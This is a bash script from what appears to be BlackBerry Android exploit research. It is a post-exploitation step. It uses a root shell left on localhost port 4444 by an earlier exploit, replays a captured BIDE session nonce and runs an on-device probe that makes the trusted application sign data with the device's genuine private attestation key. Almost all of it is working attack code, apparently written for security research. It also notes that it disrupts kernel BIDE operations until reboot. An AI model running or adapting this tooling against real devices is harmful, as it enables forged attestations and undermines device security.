#!/usr/bin/env bash
# Replay the boot's BIDE session nonce from the rooted shell (after the
# exploit's [P] stage turned PathTrust off, so uid 0 may exec from /data).
#
# Requires: a parked root shell on 127.0.0.1:4444 (the exploit's demo child),
# /data/local/tmp/bide_ctx.bin from this boot, and the probe built by hand
# (see tools/bide_probe.c header).
#
# Default action: 2002 sign-data with the device's genuine BIDE private key
# store (116 B, bide:bide) -> status 0, report + SHA-256 + ECDSA signature.
# The key never leaves the device; it is passed by path to the on-device probe.
#
# NOTE: every successful call advances the TA's session counter without
# advancing the kernel driver's copy, so kernel BIDE operations fail (144)
# until reboot. Do this on a disposable boot.
#
# Usage: bash tools/run_bide.sh [/data/local/tmp/bide_probe]
set -u
cd "$(dirname "$0")/.." || exit 1
PROBE=${1:-/tmp/bide_probe}
KEY=/data/data/com.blackberry.bide/files/com_blackberry_bide_pk
OUT=/tmp/bide_probe.out

adb pull /data/local/tmp/bide_ctx.bin /tmp/bide_ctx.bin >/dev/null || {
    echo "pull failed: no bide_ctx.bin (exploit without [B] dump?)"; exit 1; }
python3 -I tools/bide_nonce.py /tmp/bide_ctx.bin /tmp/bide_hashes.bin || exit 1

adb push "$PROBE" /data/local/tmp/bide_probe >/dev/null || { echo push failed; exit 1; }
adb push /tmp/bide_hashes.bin /data/local/tmp/ >/dev/null || { echo push hashes failed; exit 1; }
adb shell 'chmod 755 /data/local/tmp/bide_probe'

{
    echo 'echo "== id =="; id'
    echo 'echo "== pathtrust =="; cat /sys/kernel/security/pathtrust/enforce 2>&1'
    echo 'echo "== probe =="'
    echo "env LD_LIBRARY_PATH=/vendor/lib64:/system/lib64 BIDE_DUMP=1 /data/local/tmp/bide_probe /data/local/tmp/bide_hashes.bin --privstore $KEY 2002"
    echo 'echo "PROBE_RC=$?"'
    echo 'exit'
} | timeout 120 adb shell 'toybox nc 127.0.0.1 4444' > "$OUT" 2>&1

cat "$OUT"
echo "wrote $OUT"
